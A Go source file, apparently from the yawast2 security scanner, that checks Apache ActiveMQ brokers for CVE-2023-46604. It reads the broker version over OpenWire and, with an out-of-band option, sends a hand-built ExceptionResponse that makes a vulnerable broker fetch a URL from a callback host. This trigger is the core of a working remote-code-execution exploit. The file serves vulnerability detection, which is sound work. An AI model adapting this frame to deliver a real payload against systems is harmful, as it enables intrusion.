package apps

import (
	"bytes"
	"context"
	"encoding/binary"
	"net"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(ActiveMQ{}) }

const ruleActiveMQ = "app.activemq.cve-2023-46604"

// openWirePort is the broker's OpenWire port (a variable for tests).
var openWirePort = 61616

var (
	// openWireVersion is the broker's version in the WireFormatInfo it
	// sends on connecting: a marshalled string property.
	openWireVersion = regexp.MustCompile(`ProviderVersion\x09\x00.(\d+\.\d+\.\d+)`)
	// activeMQAffected are CVE-2023-46604's releases.
	activeMQAffected = [][2]string{{"0", "5.15.15"}, {"5.16.0", "5.16.6"}, {"5.17.0", "5.17.5"}, {"5.18.0", "5.18.2"}}
)

// ActiveMQ checks Apache ActiveMQ's OpenWire transport for CVE-2023-46604
// (before 5.15.16, 5.16.7, 5.17.6, and 5.18.3): a client's
// ExceptionResponse names a Throwable class and a message, and the broker
// instantiates the class with the message, unchecked. Spring's
// ClassPathXmlApplicationContext, with a URL, fetches and runs a bean
// definition: code execution without credentials, exploited widely
// (ransomware, botnets) since October 2023.
//
// Where the collected responses mention ActiveMQ (the console's realm or
// page), or show Java, it connects to OpenWire (61616 on the target's
// host) and reads the broker's version from the WireFormatInfo it sends.
// With --oob it sends the ExceptionResponse naming
// ClassPathXmlApplicationContext and a URL on the callback host: a
// vulnerable broker fetches it (certain); what it fetches isn't a bean
// definition, so nothing is created. Without --oob, an affected version is
// firm. Validated on 5.17.3 and 6.1.1 in test/labs/activemq.
type ActiveMQ struct{}

func (ActiveMQ) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.activemq",
		Name: "Apache ActiveMQ OpenWire class instantiation (CVE-2023-46604)",
		Description: "Where the site shows ActiveMQ or Java, reads the broker's version from OpenWire (61616); with --oob, " +
			"sends an ExceptionResponse that has a vulnerable broker fetch a URL on the callback host (nothing is created " +
			"from it). Without --oob, an affected version is firm.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "activemq", "java", "rce", "deserialization"},
		Rules:         []string{ruleActiveMQ},
	}
}

// activeMQAffectedVersion reports whether v is an affected release.
func activeMQAffectedVersion(v string) bool {
	pv, ok := versions.ParseVersion(v)
	if !ok {
		return false
	}
	for _, r := range activeMQAffected {
		lo, _ := versions.ParseVersion(r[0])
		hi, _ := versions.ParseVersion(r[1])
		if versions.Compare(pv, lo) >= 0 && versions.Compare(pv, hi) <= 0 {
			return true
		}
	}
	return false
}

// openWireString is a non-null OpenWire string (loose encoding): a marker,
// the length, the bytes.
func openWireString(b []byte, s string) []byte {
	b = append(b, 1)
	b = binary.BigEndian.AppendUint16(b, uint16(len(s))) //nolint:gosec // short strings
	return append(b, s...)
}

// exceptionResponse is an OpenWire ExceptionResponse (loose encoding)
// whose exception is class with message.
func exceptionResponse(class, message string) []byte {
	b := []byte{31}                         // EXCEPTION_RESPONSE
	b = binary.BigEndian.AppendUint32(b, 1) // command ID
	b = append(b, 1)                        // response required
	b = binary.BigEndian.AppendUint32(b, 1) // correlation ID
	b = append(b, 1)                        // the exception: not null
	b = openWireString(b, class)
	b = openWireString(b, message)
	out := binary.BigEndian.AppendUint32(nil, uint32(len(b))) //nolint:gosec // one short frame
	return append(out, b...)
}

func (ActiveMQ) Run(ctx context.Context, env *engine.Env) error {
	shows := stack.Of(env).Shows(stack.Language, "java")
	for _, ex := range pages(env) {
		if strings.Contains(ex.Response.Header.Get("WWW-Authenticate"), "ActiveMQ") || bytes.Contains(ex.Body, []byte("ActiveMQ")) {
			shows = true
		}
	}
	if !shows {
		return nil
	}
	hostPort := net.JoinHostPort(env.Target.Hostname(), strconv.Itoa(openWirePort))
	dial := func() net.Conn {
		dctx, cancel := context.WithTimeout(ctx, 10*time.Second)
		defer cancel()
		c, err := env.HTTP.Dial(dctx, &url.URL{Scheme: "tcp", Host: hostPort})
		if err != nil {
			return nil
		}
		_ = c.SetDeadline(time.Now().Add(10 * time.Second))
		return c
	}
	c := dial()
	if c == nil {
		return nil
	}
	greeting := make([]byte, 4096)
	n, _ := c.Read(greeting)
	greeting = greeting[:n]
	// WireFormatInfo: its size, type 1, then the magic.
	if n < 13 || greeting[4] != 1 || !bytes.Equal(greeting[5:13], []byte("ActiveMQ")) {
		_ = c.Close()
		return nil
	}
	version := ""
	if m := openWireVersion.FindSubmatch(greeting); m != nil {
		version = string(m[1])
	}
	if version != "" && !activeMQAffectedVersion(version) {
		_ = c.Close()
		return nil // a fixed release
	}
	loc := finding.Location{URL: "tcp://" + hostPort, Method: "OpenWire ExceptionResponse", Parameter: "exception", ParameterIn: "body"}
	data := map[string]string{"version": version, "port": strconv.Itoa(openWirePort)}
	if env.Settings.OOB != nil {
		var payload string
		host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
			return finding.Finding{RuleID: ruleActiveMQ, Confidence: finding.ConfidenceCertain, Location: loc,
				Evidence: inject.OOBEvidence(&inject.OOBProbe{}, payload, is, data)}, true
		})
		if ok {
			payload = "org.springframework.context.support.ClassPathXmlApplicationContext(http://" + host + "/yawast.xml)"
			_, _ = c.Write(exceptionResponse("org.springframework.context.support.ClassPathXmlApplicationContext", "http://"+host+"/yawast.xml"))
			_ = c.Close()
			return nil
		}
	}
	_ = c.Close()
	if !activeMQAffectedVersion(version) {
		return nil
	}
	data["note"] = "an affected release; --oob confirms it, by the broker fetching a URL it's told to"
	env.Emit(finding.Finding{RuleID: ruleActiveMQ, Confidence: finding.ConfidenceFirm, Location: loc,
		Evidence: finding.Evidence{Highlight: "ProviderVersion", Data: data}})
	return nil
}
